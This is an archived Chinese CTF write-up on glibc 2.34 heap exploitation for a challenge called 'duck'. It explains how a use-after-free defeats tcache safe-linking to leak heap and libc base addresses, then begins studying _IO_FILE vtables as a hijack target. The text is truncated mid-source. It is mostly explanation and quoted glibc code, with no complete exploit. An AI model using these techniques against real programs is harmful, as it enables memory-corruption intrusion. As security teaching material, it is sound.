---
title: PWN学习笔记vol.3 —— Libc-2.34的Tcache机制和_IO_FILE
author: Tover. L
blog_name: Tover's Blog
blog_url: https://tover.xyz/
source_url: https://tover.xyz/p/PWN-Note-3-Tcache-in-Libc-2-34-and-IO-File
published_at: '2025-02-20'
archived_at: '2026-12-29'
category: 03-binary-reverse
tags:
- writeup
- PWN
summary: 如题，这篇学一下高版本libc的机制，循序渐进就先用libc-2.34，以[CISCN 2022 华东北]的duck为例.
license: 版权归原作者所有
content_hash: sha256:1b4dcfe07df42793c91eeef9dd5a86ca1c29a685a11a8de627e65a877dc7237a
---

> **原文标题**：PWN学习笔记vol.3 —— Libc-2.34的Tcache机制和_IO_FILE
> **作者 / 博客**：Tover. L（[Tover's Blog](https://tover.xyz/)）
> **原文链接**：<https://tover.xyz/p/PWN-Note-3-Tcache-in-Libc-2-34-and-IO-File>
> **发布日期**：2025-02-20 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

如题，这篇学一下高版本libc的机制，循序渐进就先用libc-2.34，以[CISCN 2022 华东北]的duck为例

题目：<https://www.nssctf.cn/problem/2388>

调试的`libc`：<https://ftp.gnu.org/gnu/libc/glibc-2.34.tar.gz>

# 漏洞点

这题的漏洞点还是挺简单的，在`delete`的时候指针没有置`0`，还就是那个`uaf`

![](./images/01.webp)

另外，题目的这几个函数的`idx`都只检查了上界，没有检查下界，存在下溢漏洞（非预期？）

但是这篇主要还是学习`libc-2.34`的机制，就不用这个洞打了

# Part.1 泄露heap_base

`heap_base`依然可以用`tcachebin`泄露

但如果直接用[笔记vol.0](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/#Part-1-%E6%B3%84%E9%9C%B2heap-base)的方法去泄露的话，会发现拿到的地址会不太对劲，比如根本不在`[heap]`段，或者拿到奇数的地址

来看看这是啥情况

## libc-2.34的Tcache机制

`libc-2.34`的`tcache`机制较`libc-2.27`发生了一点变化，可以直接翻`malloc.c`

首先看`tcache_put`（`free`时会触发）

```c
/* Caller must ensure that we know tc_idx is valid and there's room
   for more chunks.  */
static __always_inline void
tcache_put (mchunkptr chunk, size_t tc_idx)
{
  tcache_entry *e = (tcache_entry *) chunk2mem (chunk);

  /* Mark this chunk as "in the tcache" so the test in _int_free will
     detect a double free.  */
  e->key = tcache_key;

  e->next = PROTECT_PTR (&e->next, tcache->entries[tc_idx]);
  tcache->entries[tc_idx] = e;
  ++(tcache->counts[tc_idx]);
}
```

这里多了一步`e->key = tcache_key`，而且`e->next`不是直接赋值`tcache->entries[tc_idx]`，而是用一个`PROTECT_PTR`宏

也就是`tcache_entry`结构体也发生了变化，多了一个`key`变量

```c
/* We overlay this structure on the user-data portion of a chunk when
   the chunk is stored in the per-thread cache.  */
typedef struct tcache_entry
{
  struct tcache_entry *next;
  /* This field exists to detect double frees.  */
  uintptr_t key;
} tcache_entry;
```

同时`tcache_get`也有变化，也是多了`e->key`的操作和一个叫`REVEAL_PTR`的宏

```c
/* Caller must ensure that we know tc_idx is valid and there's
   available chunks to remove.  */
static __always_inline void *
tcache_get (size_t tc_idx)
{
  tcache_entry *e = tcache->entries[tc_idx];
  if (__glibc_unlikely (!aligned_OK (e)))
    malloc_printerr ("malloc(): unaligned tcache chunk detected");
  tcache->entries[tc_idx] = REVEAL_PTR (e->next);
  --(tcache->counts[tc_idx]);
  e->key = 0;
  return (void *) e;
}
```

### tcache_key

首先看`key`的部分，在`malloc.c`中多了一个全局变量`tcache_key`

```c
/* Process-wide key to try and catch a double-free in the same thread.  */
static uintptr_t tcache_key;

/* The value of tcache_key does not really have to be a cryptographically
   secure random number.  It only needs to be arbitrary enough so that it does
   not collide with values present in applications.  If a collision does happen
   consistently enough, it could cause a degradation in performance since the
   entire list is checked to check if the block indeed has been freed the
   second time.  The odds of this happening are exceedingly low though, about 1
   in 2^wordsize.  There is probably a higher chance of the performance
   degradation being due to a double free where the first free happened in a
   different thread; that's a case this check does not cover.  */
static void
tcache_key_initialize (void)
{
  if (__getrandom (&tcache_key, sizeof(tcache_key), GRND_NONBLOCK)
      != sizeof (tcache_key))
    {
      tcache_key = random_bits ();
#if __WORDSIZE == 64
      tcache_key = (tcache_key << 32) | random_bits ();
#endif
    }
}
```

看`tcache_key_initialize`大概可以知道`tcache_key`是一个和`canary`类似的随机值

由`tcache_put`可以知道这东西在`free`的时候会赋在`tcachebin`堆块的`key`位置上，再来看`tcache_get`，在`tcache_get`结束的时候会把`key`置`0`，这也就相当于，`key`是一个用来表明一个堆块是否被`free`的标记

根据注释可以看到，这东西主要用来防止`double free`，翻到`malloc.c:4346`会找到在`_int_free`中会检查

```c
/* This test succeeds on double free.  However, we don't 100%
   trust it (it also matches random payload data at a 1 in
   2^<size_t> chance), so verify it's not an unlikely
   coincidence before aborting.  */
if (__glibc_unlikely (e->key == tcache_key))
  {
    tcache_entry *tmp;
    size_t cnt = 0;
    LIBC_PROBE (memory_tcache_double_free, 2, e, tc_idx);
    for (tmp = tcache->entries[tc_idx];
	 tmp;
	 tmp = REVEAL_PTR (tmp->next), ++cnt)
      {
	if (cnt >= mp_.tcache_count)
	  malloc_printerr ("free(): too many chunks detected in tcache");
	if (__glibc_unlikely (!aligned_OK (tmp)))
	  malloc_printerr ("free(): unaligned chunk detected in tcache 2");
	if (tmp == e)
	  malloc_printerr ("free(): double free detected in tcache 2");
	/* If we get here, it was a coincidence.  We've wasted a
	   few cycles, but don't abort.  */
      }
  }
```

这东西虽然防`double free`但是不防`uaf`啊，用`uaf`甚至可以泄露`tcache_key`

### PROTECT_PTR

再来看`PROTECT_PTR`和`REVEAL_PTR`，这两个其实是同一个东西，看定义

```c
/* Safe-Linking:
   Use randomness from ASLR (mmap_base) to protect single-linked lists
   of Fast-Bins and TCache.  That is, mask the "next" pointers of the
   lists' chunks, and also perform allocation alignment checks on them.
   This mechanism reduces the risk of pointer hijacking, as was done with
   Safe-Unlinking in the double-linked lists of Small-Bins.
   It assumes a minimum page size of 4096 bytes (12 bits).  Systems with
   larger pages provide less entropy, although the pointer mangling
   still works.  */
#define PROTECT_PTR(pos, ptr) \
  ((__typeof (ptr)) ((((size_t) pos) >> 12) ^ ((size_t) ptr)))
#define REVEAL_PTR(ptr)  PROTECT_PTR (&ptr, ptr)
```

根据注释可以知道这是一个用在`tcachebin`和`fastbin`中的机制

`PROTECT_PTR`是在用`ASLR`的地址去`mask`参数中的`ptr`地址，其中的`ASLR`就是`((size_t) pos) >> 12`，即`heap_base`十六进制抹去低三位

PS：要理解这个可能需要熟悉一下`ASLR`和`mmap`的机制，`ASLR`就是地址空间布局随机化， 可以简单理解为每次启动程序分配的地址都不一样，虽然是不一样，但也是用`mmap`分配的，而`mmap`分配需要页对齐，一页的大小是`4096`（也就是`0x1000`），所以`((size_t) pos) >> 12`其实是在拿`pos`所在的页的随机化的地址

`REVEAL_PTR`就是同样的操作，这里因为`&ptr`就是`pos`，所以`(((size_t) ptr) >> 12`就是`mask`，根据异或的性质就可以还原`ptr`的值

## 那么该如何泄露

先看`tcache_put`，也就是`free`

```c
e->next = PROTECT_PTR (&e->next, tcache->entries[tc_idx]);
tcache->entries[tc_idx] = e;
```

这一步相当于单链表的头插入，`tcache->entries[tc_idx]`就是`tc_idx`对应大小的`tcachebin`链表的头，而在程序开始时，`tcachebin`中没有东西，所以这个头就是`NULL`，也就是`tcache->entries[tc_idx] = 0`

那么这时套进`PROTECT_PTR`中，也就是在`free`第一个放到`tcachebin`的堆块时，会发生

```c
PROTECT_PTR (&e->next, 0) => (&e->next >> 12) ^ 0 => (&e->next >> 12) => ASLR of e
```

也就是在`free`结束后，通过`tcache->entries[tc_idx]->next`上放的是堆某一页的`ASLR`值，如果`e`是堆中第一页（前`0x1000`）的堆块的话，那么把这个`ASLR`值就是`heap_base >> 12`

知道原理后操作就很简单了，首先`add`一个堆块，然后`delete`掉，那么这个堆块就是`tcachebin`中的第一个堆块，而且也是第一页的堆块

接着利用`uaf`，把这个堆块`show`出来就可以拿到`heap_base >> 12`，左移回`12`位就是`heap_base`

# Part.2 泄露libc_base

`libc_base`的泄露方法和[笔记vol.0](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/#Part-1-%E6%B3%84%E9%9C%B2heap-base)的类似，首先进行`8`次`add`，再全部`delete`掉，那么前`7`个堆块就会把`tcachebin`填满，第`8`个堆块就会进入`unsortedbin`中，这样这个堆块的`fd`指针就会指向`main_arena+96`

PS：理论是这样，实际操作的时候需要分配第`9`个堆块把第`8`个堆块和`top_chunk`隔开，不然第`8`个堆块会和`top_chunk`合并而不是放到`unsortedbin`中，或者安排一下顺序让第`8`个堆块不在最后被`delete`也行

注意上面的`PROTECT_PTR`机制只适用于`tcachebin`和`fastbin`，并不会用于`unsortedbin`，所以直接利用`uaf`，把第`8`个堆块`show`出来就可以泄露`main_arena`地址，也即得到`libc_base`

# Part.3 打_IO_FILE

按照[笔记vol.0](https://tover.xyz/p/PWN-Note_0-Reborn-and-ez-uaf/#Part-4-free-hook%E5%86%99one-gadget)的方法，这里直接往`free_hook`中写`one_gadget`就好

但在`libc-2.34`或者更高的版本中，`free_hook`已经成为历史，在`ChangeLoge.23`中可以看到这几个`hook`都已经被移除了

![](./images/02.webp)

虽然用`libc.symbols['__free_hook']`还能找到这个符号，但是看`__libc_free`和`__libc_malloc`中也没有`free_hook`和`malloc_hook`的调用了

那么接下来该打哪呢，参考其他PWN手的经验的话，他们好像都会去打`_IO_FILE`

PS：`_IO_FILE`以前都是另一个考点的，现在还用在堆上了

## _IO_FILE

先来看看这个`_IO_FILE`是怎么回事

`_IO_FILE`的定义在`libio/bits/types/FILE.h`和`libio/bits/types/struct_FILE.h`中

```c
#ifndef __FILE_defined
#define __FILE_defined 1

struct _IO_FILE;

/* The opaque type of streams.  This is the definition used elsewhere.  */
typedef struct _IO_FILE FILE;

#endif

/* The tag name of this struct is _IO_FILE to preserve historic
   C++ mangled names for functions taking FILE* arguments.
   That name should not be used in new code.  */
struct _IO_FILE
{
  int _flags;		/* High-order word is _IO_MAGIC; rest is flags. */

  /* The following pointers correspond to the C++ streambuf protocol. */
  char *_IO_read_ptr;	/* Current read pointer */
  char *_IO_read_end;	/* End of get area. */
  char *_IO_read_base;	/* Start of putback+get area. */
  char *_IO_write_base;	/* Start of put area. */
  char *_IO_write_ptr;	/* Current put pointer. */
  char *_IO_write_end;	/* End of put area. */
  char *_IO_buf_base;	/* Start of reserve area. */
  char *_IO_buf_end;	/* End of reserve area. */

  /* The following fields are used to support backing up and undo. */
  char *_IO_save_base; /* Pointer to start of non-current get area. */
  char *_IO_backup_base;  /* Pointer to first valid character of backup area */
  char *_IO_save_end; /* Pointer to end of non-current get area. */

  struct _IO_marker *_markers;

  struct _IO_FILE *_chain;

  int _fileno;
  int _flags2;
  __off_t _old_offset; /* This used to be _offset but it's too small.  */

  /* 1+column number of pbase(); 0 is unknown. */
  unsigned short _cur_column;
  signed char _vtable_offset;
  char _shortbuf[1];

  _IO_lock_t *_lock;
#ifdef _IO_USE_OLD_IO_FILE
};

struct _IO_FILE_complete
{
  struct _IO_FILE _file;
#endif
  __off64_t _offset;
  /* Wide character stream stuff.  */
  struct _IO_codecvt *_codecvt;
  struct _IO_wide_data *_wide_data;
  struct _IO_FILE *_freeres_list;
  void *_freeres_buf;
  size_t __pad5;
  int _mode;
  /* Make sure we don't get into trouble again.  */
  char _unused2[15 * sizeof (int) - 4 * sizeof (void *) - sizeof (size_t)];
};
```

这里暂时只需要知道后面见到的`FILE`类型就是这里的`struct _IO_FILE`就好了

另一个有用的定义是`libio/libioP.h`中的`_IO_FILE_plus`

```c
/* We always allocate an extra word following an _IO_FILE.
   This contains a pointer to the function jump table used.
   This is for compatibility with C++ streambuf; the word can
   be used to smash to a pointer to a virtual function table. */

struct _IO_FILE_plus
{
  FILE file;
  const struct _IO_jump_t *vtable;
};
```

### _IO_list_all链表和FSOP

先看`file`，这里的`FILE`即上面的`_IO_FILE`类型，先重点关注里面的`_chain`指针

在`libioP.h`中，还定义了一个叫`_IO_list_all`的东西

```c
extern struct _IO_FILE_plus *_IO_list_all;
libc_hidden_proto (_IO_list_all)
```

看`libio/genops.c`的`_IO_iter_begin`和`_IO_link_in`，大概可以知道`_IO_list_all`是一个链头，而`_chain`就是单链表的`next`指针

```c
_IO_ITER
_IO_iter_begin (void)
{
  return (_IO_ITER) _IO_list_all;
}
libc_hidden_def (_IO_iter_begin)

void
_IO_link_in (struct _IO_FILE_plus *fp)
{
  if ((fp->file._flags & _IO_LINKED) == 0)
    {
      fp->file._flags |= _IO_LINKED;
#ifdef _IO_MTSAFE_IO
      _IO_cleanup_region_start_noarg (flush_cleanup);
      _IO_lock_lock (list_all_lock);
      run_fp = (FILE *) fp;
      _IO_flockfile ((FILE *) fp);
#endif
      fp->file._chain = (FILE *) _IO_list_all;
      _IO_list_all = fp;
#ifdef _IO_MTSAFE_IO
      _IO_funlockfile ((FILE *) fp);
      run_fp = NULL;
      _IO_lock_unlock (list_all_lock);
      _IO_cleanup_region_end (0);
#endif
    }
}
libc_hidden_def (_IO_link_in)
```

所以要找到这些`_IO_FILE_plus`类型变量的话，通常会用单链表遍历的方法去找，比如在源码中常见的类似以下的表达

```c
(struct _IO_FILE_plus *) _IO_list_all->file._chain

for (fp = (FILE *) _IO_list_all; fp != NULL; fp = fp->_chain)
```

在一些旧版本的`libc`中，可以通过劫持`_IO_list_all`来伪造一条链以及上面的`vtable`进行攻击，这个攻击又叫[FSOP](https://ctf-wiki.org/pwn/linux/user-mode/io-file/fsop/)

但在`libc-2.24`以后的`libc`中开始加了检查，所以就用不了了，了解一下就好

### vtable虚表

接下来重点说一下`vtable`，这里的`vtable`是仿照`C++`的多态做了个虚表

首先看`_IO_jump_t`的定义，在`libioP.h`中

```c
#define JUMP_FIELD(TYPE, NAME) TYPE NAME

struct _IO_jump_t
{
    JUMP_FIELD(size_t, __dummy);
    JUMP_FIELD(size_t, __dummy2);
    JUMP_FIELD(_IO_finish_t, __finish);
    JUMP_FIELD(_IO_overflow_t, __overflow);
    JUMP_FIELD(_IO_underflow_t, __underflow);
    JUMP_FIELD(_IO_underflow_t, __uflow);
    JUMP_FIELD(_IO_pbackfail_t, __pbackfail);
    /* showmany */
    JUMP_FIELD(_IO_xsputn_t, __xsputn);
    JUMP_FIELD(_IO_xsgetn_t, __xsgetn);
    JUMP_FIELD(_IO_seekoff_t, __seekoff);
    JUMP_FIELD(_IO_seekpos_t, __seekpos);
    JUMP_FIELD(_IO_setbuf_t, __setbuf);
    JUMP_FIELD(_IO_sync_t, __sync);
    JUMP_FIELD(_IO_doallocate_t, __doallocate);
    JUMP_FIELD(_IO_read_t, __read);
    JUMP_FIELD(_IO_write_t, __write);
    JUMP_FIELD(_IO_seek_t, __seek);
    JUMP_FIELD(_IO_close_t, __close);
    JUMP_FIELD(_IO_stat_t, __stat);
    JUMP_FIELD(_IO_showmanyc_t, __showmanyc);
    JUMP_FIELD(_IO_imbue_t, __imbue);
};
```

暂时只能看到它定义了一堆类型

那么什么地方会调用到`vtable`里的东西呢，可以看一下`libioP.h:134-288`的那一大堆宏定义

```c
/* The 'finish' function does any final cleaning up of an _IO_FILE object.
   It does not delete (free) it, but does everything else to finalize it.
   It matches the streambuf::~streambuf virtual destructor.  */
typedef void (*_IO_finish_t) (FILE *, int); /* finalize */
#define _IO_FINISH(FP) JUMP1 (__finish, FP, 0)
#define _IO_WFINISH(FP) WJUMP1 (__finish, FP, 0)

/* The 'overflow' hook flushes the buffer.
   The second argument is a character, or EOF.
   It matches the streambuf::overflow virtual function. */
typedef int (*_IO_overflow_t) (FILE *, int);
#define _IO_OVERFLOW(FP, CH) JUMP1 (__overflow, FP, CH)
#define _IO_WOVERFLOW(FP, CH) WJUMP1 (__overflow, FP, CH)

/* The 'underflow' hook tries to fills the get buffer.
   It returns the next character (as an unsigned char) or EOF.  The next
   character remains in the get buffer, and the get position is not changed.
   It matches the streambuf::underflow virtual function. */
typedef int (*_IO_underflow_t) (FILE *);
#define _IO_UNDERFLOW(FP) JUMP0 (__underflow, FP)
#define _IO_WUNDERFLOW(FP) WJUMP0 (__underflow, FP)

/* The 'uflow' hook returns the next character in the input stream
   (cast to unsigned char), and increments the read position;
   EOF is returned on failure.
   It matches the streambuf::uflow virtual function, which is not in the
   cfront implementation, but was added to C++ by the ANSI/ISO committee. */
#define _IO_UFLOW(FP) JUMP0 (__uflow, FP)
#define _IO_WUFLOW(FP) WJUMP0 (__uflow, FP)

/* The 'pbackfail' hook handles backing up.
   It matches the streambuf::pbackfail virtual function. */
typedef int (*_IO_pbackfail_t) (FILE *, int);
#define _IO_PBACKFAIL(FP, CH) JUMP1 (__pbackfail, FP, CH)
#define _IO_WPBACKFAIL(FP, CH) WJUMP1 (__pbackfail, FP, CH)

/* The 'xsputn' hook writes upto N characters from buffer DATA.
   Returns EOF or the number of character actually written.
   It matches the streambuf::xsputn virtual function. */
typedef size_t (*_IO_xsputn_t) (FILE *FP, const void *DATA,
				    size_t N);
#define _IO_XSPUTN(FP, DATA, N) JUMP2 (__xsputn, FP, DATA, N)
#define _IO_WXSPUTN(FP, DATA, N) WJUMP2 (__xsputn, FP, DATA, N)

/* The 'xsgetn' hook reads upto N characters into buffer DATA.
   Returns the number of character actually read.
   It matches the streambuf::xsgetn virtual function. */
typedef size_t (*_IO_xsgetn_t) (FILE *FP, void *DATA, size_t N);
#define _IO_XSGETN(FP, DATA, N) JUMP2 (__xsgetn, FP, DATA, N)
#define _IO_WXSGETN(FP, DATA, N) WJUMP2 (__xsgetn, FP, DATA, N)

/* The 'seekoff' hook moves the stream position to a new position
   relative to the start of the file (if DIR==0), the current position
   (MODE==1), or the end of the file (MODE==2).
   It matches the streambuf::seekoff virtual function.
   It is also used for the ANSI fseek function. */
typedef off64_t (*_IO_seekoff_t) (FILE *FP, off64_t OFF, int DIR,
				      int MODE);
#define _IO_SEEKOFF(FP, OFF, DIR, MODE) JUMP3 (__seekoff, FP, OFF, DIR, MODE)
#define _IO_WSEEKOFF(FP, OFF, DIR, MODE) WJUMP3 (__seekoff, FP, OFF, DIR, MODE)

/* The 'seekpos' hook also moves the stream position,
   but to an absolute position given by a fpos64_t (seekpos).
   It matches the streambuf::seekpos virtual function.
   It is also used for the ANSI fgetpos and fsetpos functions.  */
/* The _IO_seek_cur and _IO_seek_end options are not allowed. */
typedef off64_t (*_IO_seekpos_t) (FILE *, off64_t, int);
#define _IO_SEEKPOS(FP, POS, FLAGS) JUMP2 (__seekpos, FP, POS, FLAGS)
#define _IO_WSEEKPOS(FP, POS, FLAGS) WJUMP2 (__seekpos, FP, POS, FLAGS)

/* The 'setbuf' hook gives a buffer to the file.
   It matches the streambuf::setbuf virtual function. */
typedef FILE* (*_IO_setbuf_t) (FILE *, char *, ssize_t);
#define _IO_SETBUF(FP, BUFFER, LENGTH) JUMP2 (__setbuf, FP, BUFFER, LENGTH)
#define _IO_WSETBUF(FP, BUFFER, LENGTH) WJUMP2 (__setbuf, FP, BUFFER, LENGTH)

/* The 'sync' hook attempts to synchronize the internal data structures
   of the file with the external state.
   It matches the streambuf::sync virtual function. */
typedef int (*_IO_sync_t) (FILE *);
#define _IO_SYNC(FP) JUMP0 (__sync, FP)
#define _IO_WSYNC(FP) WJUMP0 (__sync, FP)

/* The 'doallocate' hook is used to tell the file to allocate a buffer.
   It matches the streambuf::doallocate virtual function, which is not
   in the ANSI/ISO C++ standard, but is part traditional implementations. */
typedef int (*_IO_doallocate_t) (FILE *);
#define _IO_DOALLOCATE(FP) JUMP0 (__doallocate, FP)
#define _IO_WDOALLOCATE(FP) WJUMP0 (__doallocate, FP)

/* The following four hooks (sysread, syswrite, sysclose, sysseek, and
   sysstat) are low-level hooks specific to this implementation.
   There is no correspondence in the ANSI/ISO C++ standard library.
   The hooks basically correspond to the Unix system functions
   (read, write, close, lseek, and stat) except that a FILE*
   parameter is used instead of an integer file descriptor;  the default
   implementation used for normal files just calls those functions.
   The advantage of overriding these functions instead of the higher-level
   ones (underflow, overflow etc) is that you can leave all the buffering
   higher-level functions.  */

/* The 'sysread' hook is used to read data from the external file into
   an existing buffer.  It generalizes the Unix read(2) function.
   It matches the streambuf::sys_read virtual function, which is
   specific to this implementation. */
typedef ssize_t (*_IO_read_t) (FILE *, void *, ssize_t);
#define _IO_SYSREAD(FP, DATA, LEN) JUMP2 (__read, FP, DATA, LEN)
#define _IO_WSYSREAD(FP, DATA, LEN) WJUMP2 (__read, FP, DATA, LEN)

/* The 'syswrite' hook is used to write data from an existing buffer
   to an external file.  It generalizes the Unix write(2) function.
   It matches the streambuf::sys_write virtual function, which is
   specific to this implementation. */
typedef ssize_t (*_IO_write_t) (FILE *, const void *, ssize_t);
#define _IO_SYSWRITE(FP, DATA, LEN) JUMP2 (__write, FP, DATA, LEN)
#define _IO_WSYSWRITE(FP, DATA, LEN) WJUMP2 (__write, FP, DATA, LEN)

/* The 'sysseek' hook is used to re-position an external file.
   It generalizes the Unix lseek(2) function.
   It matches the streambuf::sys_seek virtual function, which is
   specific to this implementation. */
typedef off64_t (*_IO_seek_t) (FILE *, off64_t, int);
#define _IO_SYSSEEK(FP, OFFSET, MODE) JUMP2 (__seek, FP, OFFSET, MODE)
#define _IO_WSYSSEEK(FP, OFFSET, MODE) WJUMP2 (__seek, FP, OFFSET, MODE)

/* The 'sysclose' hook is used to finalize (close, finish up) an
   external file.  It generalizes the Unix close(2) function.
   It matches the streambuf::sys_close virtual function, which is
   specific to this implementation. */
typedef int (*_IO_close_t) (FILE *); /* finalize */
#define _IO_SYSCLOSE(FP) JUMP0 (__close, FP)
#define _IO_WSYSCLOSE(FP) WJUMP0 (__close, FP)

/* The 'sysstat' hook is used to get information about an external file
   into a struct stat buffer.  It generalizes the Unix fstat(2) call.
   It matches the streambuf::sys_stat virtual function, which is
   specific to this implementation. */
typedef int (*_IO_stat_t) (FILE *, void *);
#define _IO_SYSSTAT(FP, BUF) JUMP1 (__stat, FP, BUF)
#define _IO_WSYSSTAT(FP, BUF) WJUMP1 (__stat, FP, BUF)

/* The 'showmany' hook can be used to get an image how much input is
   available.  In many cases the answer will be 0 which means unknown
   but some cases one can provide real information.  */
typedef int (*_IO_showmanyc_t) (FILE *);
#define _IO_SHOWMANYC(FP) JUMP0 (__showmanyc, FP)
#define _IO_WSHOWMANYC(FP) WJUMP0 (__showmanyc, FP)

/* The 'imbue' hook is used to get information about the currently
   installed locales.  */
typedef void (*_IO_imbue_t) (FILE *, void *);
#define _IO_IMBUE(FP, LOCALE) JUMP1 (__imbue, FP, LOCALE)
#define _IO_WIMBUE(FP, LOCALE) WJUMP1 (__imbue, FP, LOCALE)
```

其中的`JUMPN`可以理解为是调用有`N+1`个参数的函数，而第一个参数是固定`FP`，定义也在`libioP.h`中

```c
#define JUMP0(FUNC, THIS) (_IO_JUMPS_FUNC(THIS)->FUNC) (THIS)
#define JUMP1(FUNC, THIS, X1) (_IO_JUMPS_FUNC(THIS)->FUNC) (THIS, X1)
#define JUMP2(FUNC, THIS, X1, X2) (_IO_JUMPS_FUNC(THIS)->FUNC) (THIS, X1, X2)
#define JUMP3(FUNC, THIS, X1,X2,X3) (_IO_JUMPS_FUNC(THIS)->FUNC) (THIS, X1,X2, X3)
#define JUMP_INIT(NAME, VALUE) VALUE
#define JUMP_INIT_DUMMY JUMP_INIT(dummy, 0), JUMP_INIT (dummy2, 0)

#define WJUMP0(FUNC, THIS) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS)
#define WJUMP1(FUNC, THIS, X1) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS, X1)
#define WJUMP2(FUNC, THIS, X1, X2) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS, X1, X2)
#define WJUMP3(FUNC, THIS, X1,X2,X3) (_IO_WIDE_JUMPS_FUNC(THIS)->FUNC) (THIS, X1,X2, X3)
```

可以看到接着会调用`_IO_JUMPS_FUNC`或`_IO_WIDE_JUMPS_FUNC`

```c
/* Type of MEMBER in struct type TYPE.  */
#define _IO_MEMBER_TYPE(TYPE, MEMBER) __typeof__ (((TYPE){}).MEMBER)

/* Essentially ((TYPE *) THIS)->MEMBER, but avoiding the aliasing
   violation in case THIS has a different pointer type.  */
#define _IO_CAST_FIELD_ACCESS(THIS, TYPE, MEMBER) \
  (*(_IO_MEMBER_TYPE (TYPE, MEMBER) *)(((char *) (THIS)) \
				       + offsetof(TYPE, MEMBER)))

#define _IO_JUMPS_FILE_plus(THIS) \
  _IO_CAST_FIELD_ACCESS ((THIS), struct _IO_FILE_plus, vtable)
# define _IO_JUMPS_FUNC(THIS) (IO_validate_vtable (_IO_JUMPS_FILE_plus (THIS)))

#define _IO_WIDE_JUMPS(THIS) \
  _IO_CAST_FIELD_ACCESS ((THIS), struct _IO_FILE, _wide_data)->_wide_vtable
#define _IO_WIDE_JUMPS_FUNC(THIS) _IO_WIDE_JUMPS(THIS)
```

继续追下去，可以发现在调用`_IO_JUMPS_FUNC`时会调用`IO_validate_vtable`对`FP`的合法性进行检查

PS：直接看这里的话好像调用`_IO_WIDE_JUMPS_FUNC`并没有检查，有空再继续追一下（挖坑

```c
/* Perform vtable pointer validation.  If validation fails, terminate
   the process.  */
static inline const struct _IO_jump_t *
IO_validate_vtable (const struct _IO_jump_t *vtable)
{
  /* Fast path: The vtable pointer is within the __libc_IO_vtables
     section.  */
  uintptr_t section_length = __stop___libc_IO_vtables - __start___libc_IO_vtables;
  uintptr_t ptr = (uintptr_t) vtable;
  uintptr_t offset = ptr - (uintptr_t) __start___libc_IO_vtables;
  if (__glibc_unlikely (offset >= section_length))
    /* The vtable pointer is not in the expected section.  Use the
       slow path, which will terminate the process if necessary.  */
    _IO_vtable_check ();
  return vtable;
}
```

这里的意思是，`vtable`要落在`__start___libc_IO_vtables`到`__stop___libc_IO_vtables`之间，这位置放的是`libc`内置的`_IO_jump_t`结构体，**正常情况下**这部分是不可写的

至于上面有哪些`_IO_jump_t`结构体，可以源码中搜索`JUMP_INIT_DUMMY`，因为内置的`_IO_jump_t`结构体都会用`JUMP_INIT_DUMMY`放两个`0`在头部，原理未明

```c
#define JUMP_INIT(NAME, VALUE) VALUE
#define JUMP_INIT_DUMMY JUMP_INIT(dummy, 0), JUMP_INIT (dummy2, 0)
```

继续看，如果检查的`vtable`不落在`__start___libc_IO_vtables`到`__stop___libc_IO_vtables`之间的话，就会调用`_IO_vtable_check`做进一步检查

这个函数在`libio/vtables.c`中，暂时没看出在干啥，据说是检查是否重构或是动态链接库中的`vtable`

```c
void attribute_hidden
_IO_vtable_check (void)
{
#ifdef SHARED
  /* Honor the compatibility flag.  */
  void (*flag) (void) = atomic_load_relaxed (&IO_accept_foreign_vtables);
#ifdef PTR_DEMANGLE
  PTR_DEMANGLE (flag);
#endif
  if (flag == &_IO_vtable_check)
    return;

  /* In case this libc copy is in a non-default namespace, we always
     need to accept foreign vtables because there is always a
     possibility that FILE * objects are passed across the linking
     boundary.  */
  {
    Dl_info di;
    struct link_map *l;
    if (!rtld_active ()
        || (_dl_addr (_IO_vtable_check, &di, &l, NULL) != 0
            && l->l_ns != LM_ID_BASE))
      return;
  }

#else /* !SHARED */
  /* We cannot perform vtable validation in the static dlopen case
     because FILE * handles might be passed back and forth across the
     boundary.  Therefore, we disable checking in this case.  */
  if (__dlopen != NULL)
    return;
#endif

  __libc_fatal ("Fatal error: glibc detected an invalid stdio handle\n");
}
```

#### 举个栗子

看完这机制就挺复杂的，那么我要怎么去找攻击链呢，这里举个栗子

比如说我发现`__finish`的函数有可利用的漏洞，我就要去找什么地方调用了这个函数，根据宏定义，就是找`_IO_FINISH`这个函数

随便翻了一下，这东西在`libio/iofclose.c`的`_IO_new_fclose`函数和`libio/iovdprintf.c`的`__vdprintf_internal`函数中调用了`_IO_FINISH`

那么接下来我就要继续追哪个地方可以调用这两个函数，然后怎样可以构造函数的参数之类的

注意因为有`IO_validate_vtable`的检查，`vtable`只能覆盖为`libc`库内置的`_IO_jump_t`结构体，而这些结构体又是`const`的，里面的指针不能被覆盖，所以好像就只能找`libc`的漏洞去打了

### exit的攻击链（NG）

除了从底层的宏定义追上去外，也可以从顶层看程序调用了什么`IO`相关的函数追下去，而且这样好像更高效

这里用`exit`函数举个栗子，因为大部分的程序都会通过`exit`函数退出，所以具有一定的通用性

**不过**这个题目的程序并没有退出的机制，`main`函数中就是一个`while`的死循环，就并不适用这样的攻击链

#### main函数的return

先来看一个有趣的结论：`main`函数结束`return`的时候其实也是调用`exit`结束程序的

这个追一下源码就好，首先程序开始都是通过`_libc_start_main`进入`main`函数，这东西在`csu/libc-start.c`中

```c
/* Note: The init and fini parameters are no longer used.  fini is
   completely unused, init is still called if not NULL, but the
   current startup code always passes NULL.  (In the future, it would
   be possible to use fini to pass a version code if init is NULL, to
   indicate the link-time glibc without introducing a hard
   incompatibility for new programs with older glibc versions.)

   For dynamically linked executables, the dynamic segment is used to
   locate constructors and destructors.  For statically linked
   executables, the relevant symbols are access directly.  */
STATIC int
LIBC_START_MAIN (int (*main) (int, char **, char ** MAIN_AUXVEC_DECL),
		 int argc, char **argv,
#ifdef LIBC_START_MAIN_AUXVEC_ARG
		 ElfW(auxv_t) *auxvec,
#endif
		 __typeof (main) init,
		 void (*fini) (void),
		 void (*rtld_fini) (void), void *stack_end)
{
#ifndef SHARED
  char **ev = &argv[argc + 1];

  __environ = ev;

  /* Store the lowest stack address.  This is done in ld.so if this is
     the code for the DSO.  */
  __libc_stack_end = stack_end;

# ifdef HAVE_AUX_VECTOR
  /* First process the auxiliary vector since we need to find the
